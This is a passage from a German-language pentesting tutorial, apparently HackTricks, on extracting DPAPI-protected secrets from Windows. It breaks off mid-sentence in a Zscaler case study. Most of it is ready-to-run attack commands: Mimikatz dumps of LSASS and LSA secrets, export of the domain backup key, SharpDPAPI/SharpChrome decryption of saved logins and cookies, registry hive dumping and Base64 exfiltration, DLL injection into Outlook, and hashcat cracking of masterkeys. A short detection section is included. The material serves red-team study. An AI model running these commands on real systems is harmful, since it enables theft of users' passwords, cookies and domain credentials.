# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI – Passwörter extrahieren

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Was ist DPAPI?

Die Data Protection API (DPAPI) wird hauptsächlich im Windows-Betriebssystem für die **symmetrische Verschlüsselung asymmetrischer privater Schlüssel** verwendet. Dabei dienen Benutzer- oder Systemgeheimnisse als wesentliche Entropiequelle. Dieser Ansatz vereinfacht die Verschlüsselung für Entwickler, da sie Daten mit einem Schlüssel verschlüsseln können, der aus den Anmeldegeheimnissen des Benutzers oder – bei der Systemverschlüsselung – aus den Domänenauthentifizierungsgeheimnissen des Systems abgeleitet wird, wodurch Entwickler die Verschlüsselungsschlüssel nicht selbst schützen müssen.

DPAPI wird am häufigsten über die Funktionen **`CryptProtectData` und `CryptUnprotectData`** verwendet. Damit können Anwendungen Daten im Sicherheitskontext des aktuell angemeldeten Prozesses verschlüsseln und entschlüsseln. Standardmäßig können die Daten nur im selben Benutzer- oder Systemkontext entschlüsselt werden, in dem sie verschlüsselt wurden.<sup>[[2]](#references)[[3]](#references)</sup>

Diese Funktionen akzeptieren auch einen optionalen **Entropieparameter** , der bei der Verschlüsselung und Entschlüsselung verwendet wird. Mit optionaler Entropie geschützte Daten können nur mit demselben Entropiewert entschlüsselt werden.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Schlüsselerzeugung für Benutzer

DPAPI leitet aus den Anmeldedaten des Benutzers einen benutzerspezifischen Wert ab (oft als **Vorschlüssel** bezeichnet). Die genaue Ableitung hängt vom Konto und der Version des Betriebssystems ab. Impacket versucht beispielsweise einen HMAC-SHA1-Pfad auf Grundlage des SHA-1-Digests des UTF-16LE-Passworts, einen weiteren auf Grundlage des MD4-/NT-Hashes des Passworts sowie einen PBKDF2-SHA256-abgeleiteten Pfad für geschützte Benutzer. Deshalb können Offline-Tools das erforderliche Material oft sowohl aus dem Klartextpasswort als auch aus einem verfügbaren NT-Hash ableiten.<sup>[[2]](#references)[[10]](#references)</sup>

Das ist besonders interessant, denn wenn ein Angreifer den Passwort-Hash eines Benutzers erlangen kann, kann er:

- **Alle mit DPAPI verschlüsselten Daten entschlüsseln** , die mit dem Schlüssel dieses Benutzers verschlüsselt wurden, ohne eine API aufrufen zu müssen
- Offline versuchen, das Passwort zu **knacken** , um den gültigen DPAPI-Schlüssel zu ermitteln

DPAPI verwaltet für jeden Benutzer einen oder mehrere **Hauptschlüssel** , anstatt für jeden geschützten Blob einen neuen Hauptschlüssel zu erstellen. Jeder Hauptschlüssel hat eine **GUID** (Globally Unique Identifier), und ein verschlüsselter Blob vermerkt, welcher Hauptschlüssel ihn schützt.<sup>[[2]](#references)</sup>

Die Hauptschlüssel werden im Verzeichnis **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** gespeichert; `{SID}` ist dabei der Security Identifier des Benutzers. Die Hauptschlüsseldatei enthält Material, das durch den **Vorschlüssel** des Benutzers geschützt ist, sowie bei Domänenbenutzern Wiederherstellungsmaterial, das durch einen **Domänen-Sicherungsschlüssel** geschützt ist.<sup>[[2]](#references)</sup>

Beachten Sie, dass der **Domänenschlüssel, der zum Verschlüsseln des Hauptschlüssels verwendet wird, auf den Domänencontrollern liegt und sich nie ändert**. Hat ein Angreifer also Zugriff auf den Domänencontroller, kann er den Domänen-Sicherungsschlüssel abrufen und die Hauptschlüssel aller Benutzer der Domäne entschlüsseln.<sup>[[2]](#references)</sup>

Die verschlüsselten Blobs enthalten in ihren Headern die **GUID des Hauptschlüssels** , mit dem die darin enthaltenen Daten verschlüsselt wurden.

> [!TIP]
> Verschlüsselte DPAPI-Blobs beginnen mit **`01 00 00 00`**

Hauptschlüssel finden:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

So sehen mehrere Hauptschlüssel eines Benutzers aus:

![Was ist DPAPI – Schlüsselgenerierung für Benutzer: So sieht eine Reihe von Hauptschlüsseln eines Benutzers aus](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Schlüsselgenerierung für Computer/System

Dieser Schlüssel wird vom Computer zum Verschlüsseln von Daten verwendet. Er basiert auf dem **DPAPI_SYSTEM-LSA-Geheimnis**, einem speziellen Schlüssel, auf den nur der SYSTEM-Benutzer zugreifen kann. Dieser Schlüssel wird zum Verschlüsseln von Daten verwendet, auf die das System selbst zugreifen können muss, etwa computerweite Anmeldedaten oder systemweite Geheimnisse.<sup>[[2]](#references)</sup>

Beachte, dass diese Schlüssel **keine Domänensicherung haben** und daher nur lokal zugänglich sind:

- **Mimikatz** kann darauf zugreifen, indem es mit folgendem Befehl LSA-Geheimnisse ausliest: `mimikatz lsadump::secrets`
- Das Geheimnis ist in der Registrierung gespeichert. Daher könnte ein Administrator **die DACL-Berechtigungen ändern, um darauf zuzugreifen**. Der Registrierungspfad lautet: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Eine Offline-Extraktion aus Registrierungs-Hives ist ebenfalls möglich. Speichere als Administrator auf dem Zielsystem beispielsweise die Hives und exfiltriere sie:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Rufe anschließend auf deinem Analysecomputer das DPAPI_SYSTEM-LSA-Geheimnis aus den Hives ab und verwende es, um DPAPI-Blobs mit Computerbereich zu entschlüsseln (zum Beispiel computerseitig geschützte Anmeldedaten von Anwendungen oder WLAN-Profile):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

DPAPI-Beispiel für Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Mit DPAPI geschützte Daten

Zu den durch DPAPI geschützten personenbezogenen Daten gehören:

- Windows-Anmeldedaten
- Passwörter und Auto-Vervollständigungsdaten von Internet Explorer und Google Chrome
- Passwörter für E-Mail- und interne FTP-Konten in Anwendungen wie Outlook und Windows Mail
- Passwörter für freigegebene Ordner, Ressourcen, drahtlose Netzwerke und den Windows-Tresor, einschließlich Verschlüsselungsschlüsseln
- Passwörter für Remotedesktopverbindungen, .NET Passport und private Schlüssel für verschiedene Verschlüsselungs- und Authentifizierungszwecke
- Vom Anmeldeinformations-Manager verwaltete Netzwerkpasswörter sowie personenbezogene Daten in Anwendungen, die CryptProtectData verwenden, etwa Skype, MSN Messenger und weitere
- Verschlüsselte Blobs in der Registrierung
- ...

Zu den systemseitig geschützten Daten gehören:
- WLAN-Passwörter
- ...

Passwörter geplanter Aufgaben sind ein separates Thema im Zusammenhang mit LSA-Geheimnissen. Eine Aufgabe, die mit dem [Anmeldetyp „Kennwort“](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) registriert wurde, kann ein Kennwort für die Wiederherstellung eines lokalen Administratorkontos oder von SYSTEM speichern; bei einer S4U-Aufgabe oder einer Aufgabe mit interaktivem Token ist dadurch nicht belegt, dass ein Kennwort gespeichert wurde. Der Prinzipal und der Anmeldetyp einer Aufgabe sind aussagekräftigere Indikatoren als allein der Name des Ausführungskontos.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Optionen zum Extrahieren von Hauptschlüsseln

- Wenn der Benutzer über Domänenadministratorrechte verfügt, kann er auf den **Domänensicherungsschlüssel** zugreifen, um alle Benutzermasterschlüssel in der Domäne zu entschlüsseln:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Mit lokalen Administratorrechten ist es möglich, auf den **LSASS-Speicher** zuzugreifen, um die DPAPI-Masterschlüssel aller angemeldeten Benutzer und den SYSTEM-Schlüssel zu extrahieren.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Wenn der Benutzer über lokale Administratorrechte verfügt, kann er auf das **DPAPI_SYSTEM-LSA-Geheimnis** zugreifen, um die Masterschlüssel des Computers zu entschlüsseln:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Wenn das Passwort oder der NTLM-Hash des Benutzers bekannt ist, können Sie die **Masterschlüssel des Benutzers direkt entschlüsseln**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Wenn Sie als Benutzer in einer Sitzung angemeldet sind, können Sie beim DC den **Sicherungsschlüssel anfordern, um die Masterschlüssel per RPC zu entschlüsseln**. Wenn Sie lokaler Administrator sind und der Benutzer angemeldet ist, können Sie dafür **sein Sitzungstoken stehlen** :

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Tresor auflisten

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Auf DPAPI-verschlüsselte Daten zugreifen

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>DPAPI-verschlüsselte Daten finden

Häufige **Dateien, die durch Benutzer geschützt werden** , befinden sich unter:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Ändern Sie in den obigen Pfaden auch `\Roaming\` zu `\Local\`.

Beispiele für die Aufzählung:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) kann DPAPI-verschlüsselte Blobs im Dateisystem, in der Registrierung und als B64-Blobs finden:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Beachten Sie, dass [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (aus demselben Repository) verwendet werden kann, um sensible DPAPI-Daten wie Cookies zu entschlüsseln.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Schnellrezepte für Chromium/Edge/Electron (SharpChrome)

- Aktueller Benutzer, interaktive Entschlüsselung gespeicherter Anmeldedaten/Cookies (funktioniert auch mit an die App gebundenen Cookies ab Chrome 127, da der zusätzliche Schlüssel im Benutzerkontext aus dem Anmeldeinformations-Manager des Benutzers abgerufen wird):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Offline-Analyse, wenn Sie nur über Dateien verfügen. Extrahieren Sie zuerst den AES-Zustandsschlüssel aus „Local State“ des Profils und verwenden Sie ihn dann, um die Cookie-Datenbank zu entschlüsseln:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Domänenweite/Remote-Triage, wenn Sie über den DPAPI-Domänensicherungsschlüssel (PVK) und Administratorrechte auf dem Zielhost verfügen:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Wenn Sie über einen DPAPI-Prekey/Credkey des Benutzers (aus LSASS) verfügen, können Sie das Knacken des Passworts überspringen und Profildaten direkt entschlüsseln:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Hinweise
- Neuere Chrome-/Edge-Versionen speichern bestimmte Cookies möglicherweise mit „App-Bound“-Verschlüsselung. Eine Offline-Entschlüsselung dieser speziellen Cookies ist ohne den zusätzlichen App-Bound-Schlüssel nicht möglich. Führen Sie SharpChrome im Kontext des Zielbenutzers aus, um ihn automatisch abzurufen. Siehe den unten erwähnten Chrome-Sicherheitsblogbeitrag.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Auf Schlüssel und Daten zugreifen

- **Verwenden Sie SharpDPAPI** , um Anmeldedaten aus DPAPI-verschlüsselten Dateien der aktuellen Sitzung auszulesen:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Informationen zu Anmeldedaten abrufen** , etwa die verschlüsselten Daten und den guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Auf Masterkeys zugreifen**:

Einen Masterkey eines Benutzers entschlüsseln und dabei über RPC den **Domänen-Sicherungsschlüssel** anfordern:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Das Tool **SharpDPAPI** unterstützt außerdem folgende Argumente zum Entschlüsseln von Masterkeys (beachten Sie, dass Sie mit `/rpc` den Domänen-Sicherungsschlüssel abrufen, mit `/password` ein Klartextpasswort verwenden oder mit `/pvk` eine Datei mit dem privaten DPAPI-Domänenschlüssel angeben können …):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Daten mit einem Masterkey entschlüsseln**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Das Tool **SharpDPAPI** unterstützt außerdem folgende Argumente zum Entschlüsseln von `credentials|vaults|rdg|keepass|triage|blob|ps` (beachten Sie, dass Sie mit `/rpc` den Domänen-Sicherungsschlüssel abrufen und mit `/password` ein Klartextpasswort verwenden können, mit `/pvk` eine Datei mit dem privaten DPAPI-Domänenschlüssel angeben und mit `/unprotect` die Sitzung des aktuellen Benutzers verwenden können …):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- DPAPI-Prekey/Credkey direkt verwenden (kein Passwort erforderlich)

Wenn Sie LSASS auslesen können, gibt Mimikatz häufig einen DPAPI-Schlüssel pro Anmeldung aus, mit dem sich die Masterkeys des Benutzers entschlüsseln lassen, ohne das Klartextpasswort zu kennen. Übergeben Sie diesen Wert direkt an das Tool:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Einige Daten mit der **aktuellen Benutzersitzung** entschlüsseln:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Offline-Entschlüsselung mit Impacket dpapi.py

Wenn Sie die SID und das Passwort (oder den NT-Hash) des Opfers kennen, können Sie DPAPI-Masterkeys und Credential-Manager-Blobs vollständig offline mit Impackets dpapi.py entschlüsseln.<sup>[[10]](#references)[[11]](#references)</sup>

- Artefakte auf dem Datenträger identifizieren:
  - Credential-Manager-Blob(s): %APPDATA%\Microsoft\Credentials\<hex>
  - Passender Masterkey: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Wenn die Dateiübertragung unzuverlässig ist, kodieren Sie die Dateien auf dem Host mit Base64 und kopieren Sie die Ausgabe:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Den Masterkey mit der SID und dem Passwort/Hash des Benutzers entschlüsseln:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Den entschlüsselten Masterkey verwenden, um den Credential-Blob zu entschlüsseln:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Mit diesem Vorgehen lassen sich häufig Domänenanmeldedaten wiederherstellen, die von Anwendungen im Windows Credential Manager gespeichert wurden, darunter auch Administratorkonten (z. B. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Umgang mit optionaler Entropie („Entropie von Drittanbietern“)

Einige Anwendungen übergeben `CryptProtectData` einen zusätzlichen **Entropie** -Wert. Ohne diesen Wert kann der Blob nicht entschlüsselt werden, selbst wenn der richtige Masterkey bekannt ist. Die Entropie zu ermitteln, ist daher unerlässlich, wenn auf diese Weise geschützte Anmeldedaten das Ziel sind (z. B. Microsoft Outlook oder bestimmte VPN-Clients).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) ist eine DLL im Benutzermodus, die die DPAPI-Funktionen im Zielprozess abfängt und bereitgestellte optionale Entropiewerte transparent protokolliert. Wird EntropyCapture im Modus **DLL-Injektion** auf Prozesse wie `outlook.exe` oder `vpnclient.exe` angewendet, wird eine Datei ausgegeben, die jeden Entropiepuffer dem aufrufenden Prozess und Blob zuordnet. Die erfasste Entropie kann später an **SharpDPAPI** (`/entropy:`) oder **Mimikatz** (`/entropy:<file>`) übergeben werden, um die Daten zu entschlüsseln.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Masterkeys offline knacken (Hashcat & DPAPISnoop)

Microsoft führte ab Windows 10 v1607 (2016) ein Masterkey-Format mit **Kontext 3** ein. `hashcat` v6.2.6 (Dezember 2023) fügte die Hash-Modi **22100** hinzu (DPAPI-Masterkey v1, Kontext ), **22101** (Kontext 1) und **22102** (Kontext 3), die GPU-beschleunigtes Knacken von Benutzerpasswörtern direkt aus der Masterkey-Datei ermöglichen. Angreifer können daher Wörterbuch- oder Brute-Force-Angriffe durchführen, ohne mit dem Zielsystem zu interagieren.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) automatisiert den Vorgang:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Das Tool kann auch Credential- und Vault-Blobs analysieren, sie mit geknackten Schlüsseln entschlüsseln und Passwörter im Klartext exportieren.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Auf Daten anderer Computer zugreifen

In **SharpDPAPI und SharpChrome** können Sie die Option **`/server:HOST`** angeben, um auf die Daten eines Remote-Computers zuzugreifen. Natürlich müssen Sie Zugriff auf diesen Computer haben; im folgenden Beispiel wird vorausgesetzt, dass der **Domänensicherungsschlüssel bekannt ist**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Verbindung zur SSRS-Berichtsserverdatenbank

Auf einem Host mit SQL Server Reporting Services (SSRS) kann `RSReportServer.config` ein verschlüsseltes `<Dsn>` für die Berichtsserverdatenbank enthalten.<sup>[[15]](#references)</sup> SSRS schützt diese Verbindungseinstellungen mit einem **lokalen Schlüssel auf Computerebene**; Anmeldeinformationen für externe Berichtsdatenquellen werden stattdessen mit dem symmetrischen Schlüssel der Berichtsserverdatenbank verschlüsselt.<sup>[[14]](#references)</sup>

Im beschriebenen Fall extrahierte der Angreifer den `Dsn` und versuchte, die Base64-dekodierten Bytes mit `ProtectedData.Unprotect` und dem Bereich `LocalMachine` zu entschlüsseln.<sup>[[13]](#references)</sup>

Wenn Sie Lesezugriff auf die SSRS-Konfigurationsdatei auf dem Computer haben, der sie geschützt hat, ermitteln Sie den tatsächlichen Instanzpfad und prüfen Sie den Wert. Der Beispielpfad gilt für SSRS 2017 und höher; für den Schutz auf Computerebene ist kein SSRS-Dienstkontokontext erforderlich.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Ein leerer oder fehlender `Dsn`-Wert bietet dieser Methode nichts zum Entschlüsseln.<sup>[[15]](#references)</sup> Eine entschlüsselte Verbindungszeichenfolge enthält **nicht** zwangsläufig ein wiederverwendbares Passwort: SSRS kann sein Dienstkonto verwenden, oder für ein konfiguriertes Domänenkonto können separate Einstellungen für `LogonUser`, `LogonDomain` und `LogonCred` vorhanden sein.<sup>[[15]](#references)</sup> Wenn Sie nur den verschlüsselten Wert auf einen anderen Computer kopieren, erhält dieser dadurch nicht den Schutzschlüssel des ursprünglichen Hosts.<sup>[[14]](#references)</sup>

Weitere Zugriffswege auf SQL Server finden Sie unter [MSSQL-Penetrationstests](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/).

## <span class="translation-source-anchor" id="other-tools"></span>Weitere Tools

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) ist ein Tool, das die Extraktion aller Benutzer und Computer aus dem LDAP-Verzeichnis sowie die Extraktion des Sicherungsschlüssels des Domänencontrollers über RPC automatisiert. Anschließend ermittelt das Skript die IP-Adressen aller Computer und führt auf jedem Computer einen smbclient-Aufruf aus, um alle DPAPI-Blobs aller Benutzer abzurufen und mit dem Domänensicherungsschlüssel zu entschlüsseln.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

Mit der aus LDAP extrahierten Computerliste können Sie jedes Subnetz finden, selbst wenn Sie es vorher nicht kannten !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI) kann durch DPAPI geschützte Geheimnisse automatisch auslesen. Die Version 2.x führte Folgendes ein:<sup>[[9]](#references)</sup>

* Paralleles Sammeln von Blobs auf Hunderten von Hosts
* Verarbeitung von **Kontext-3** -Masterkeys und automatische Integration des Hashcat-Crackings
* Unterstützung für verschlüsselte Chrome-Cookies mit „App-Bound“-Schutz (siehe nächsten Abschnitt)
* Ein neuer **`--snapshot`** -Modus, der Endpunkte wiederholt abfragt und neu erstellte Blobs ermittelt 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) ist ein C#-Parser für Masterkey-, Anmeldedaten- und Tresordateien, der Hashcat-/JtR-Formate ausgeben und optional automatisch Cracking-Versuche starten kann. Das Tool unterstützt vollständig Maschinen- und Benutzer-Masterkey-Formate bis einschließlich Windows 11 24H1.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Häufige Erkennungsmerkmale

- Zugriffe auf Dateien in `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` und anderen DPAPI-bezogenen Verzeichnissen.
    - Insbesondere über Netzwerkfreigaben wie **C$** oder **ADMIN$**.
- Verwendung von **Mimikatz**, **SharpDPAPI** oder ähnlichen Tools, um auf den LSASS-Speicher zuzugreifen oder Masterkeys auszulesen.
- Ereignis **4662**: *Ein Vorgang wurde an einem Objekt ausgeführt* – kann mit Zugriffen auf das **`BCKUPKEY`** -Objekt korreliert werden.
- Ereignis **4673/4674** , wenn ein Prozess *SeTrustedCredManAccessPrivilege* (Anmeldeinformationsverwaltung) anfordert

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>Sicherheitslücken und Ökosystemänderungen 2023–2025

* **CVE-2023-36004 – Spoofing des sicheren Windows-DPAPI-Kanals** (November 2023). Ein Angreifer mit Netzwerkzugriff konnte ein Domänenmitglied dazu verleiten, einen manipulierten DPAPI-Sicherungsschlüssel abzurufen, wodurch sich Benutzer-Masterkeys entschlüsseln ließen. Im kumulativen Update vom November 2023 behoben – Administratoren sollten sicherstellen, dass Domänencontroller und Arbeitsstationen vollständig aktualisiert sind.<sup>[[4]](#references)</sup>
* **Chrome 127: „App-Bound“-Cookie-Verschlüsselung** (Juli 2024) ersetzte den bisherigen, ausschließlich auf DPAPI basierenden Schutz durch einen zusätzlichen Schlüssel, der in der **Anmeldeinformationsverwaltung** des Benutzers gespeichert wird. Für die Offline-Entschlüsselung von Cookies sind nun sowohl der DPAPI-Masterkey als auch der **GCM-gekapselte App-Bound-Schlüssel** erforderlich. SharpChrome v2.3 und DonPAPI 2.x können den zusätzlichen Schlüssel wiederherstellen, wenn sie im Benutzerkontext ausgeführt werden.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Fallstudie: Zscaler Client Connector – benutzerdefinierte, von der SID abgeleitete Entropie

Zscaler Client Connector speichert mehrere Konfigurationsdateien unter `C:\ProgramData\Zscaler` (z. B. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Jede Datei wird mit **DPAPI (Computerbereich)** verschlüsselt, aber der Anbieter stellt **benutzerdefinierte Entropie** bereit, die *zur Laufzeit berechnet* wird, anstatt auf dem Datenträger gespeichert zu sein.<sup>[[1]](#references)</sup>

Die Entropie wird aus zwei Elementen rekonstruiert:

1. Ein fest codiertes Geheimnis, das in `ZSACredentialProvider.dll` eingebettet ist.
